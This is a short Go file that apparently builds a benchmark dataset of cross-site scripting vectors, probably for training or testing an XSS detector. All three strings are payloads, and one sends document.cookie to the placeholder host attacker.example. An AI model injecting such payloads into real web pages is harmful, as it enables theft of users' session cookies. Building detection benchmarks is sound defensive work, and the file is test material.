package corpus

// BuildBenchmarkRows returns the Train / Holdout benchmark dataset of XSS
// vectors. Hard negatives keep ordinary event-handler words in benign rows.
func BuildBenchmarkRows() []string {
	return []string{
		"search_term\"><svg onload=fetch('//attacker.example/?c='+document.cookie)>",
		"javascript:alert(document.domain)",
		"<details open ontoggle=confirm(1)>",
	}
}
